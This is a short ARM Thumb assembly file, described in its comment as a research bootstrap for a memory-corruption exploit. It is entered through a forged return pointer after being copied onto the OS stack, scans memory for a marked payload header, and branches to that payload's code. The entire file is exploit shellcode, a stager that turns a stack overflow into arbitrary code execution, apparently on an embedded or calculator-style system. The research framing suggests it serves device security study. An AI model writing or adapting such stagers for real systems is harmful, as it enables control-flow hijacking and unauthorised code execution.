/* Research bootstrap copied from an Archive record to the OS stack.
 * A forged return pointer enters these bytes at data offset 32. Locate the
 * BOOTMARK header at its current Archive address and jump to its data+112.
 * This only tests relocation of the entry point, not App image rebasing.
 */
.syntax unified
.thumb
.section .text,"ax",%progbits
.global evo_entry
.type evo_entry,%function
.thumb_func
evo_entry:
    ldr r0,=0x00ffffd4
scan:
    ldr r1,[r0]
    ldr r2,=0x23455432
    cmp r1,r2
    bne failed
    ldr r1,[r0,#28]
    ldr r2,=0xe80ee801
    cmp r1,r2
    bne advance
    ldrb r1,[r0,#4]
    cmp r1,#255
    beq found
advance:
    ldr r1,[r0,#16]
    adds r1,#3
    bic r1,r1,#3
    subs r0,r0,r1
    subs r0,#44
    b scan
found:
    ldr r1,[r0,#16]
    mov r5,r0
    subs r0,r0,r1
    adds r0,#112
    orr r0,#1
    bx r0
failed:
    b failed
.ltorg
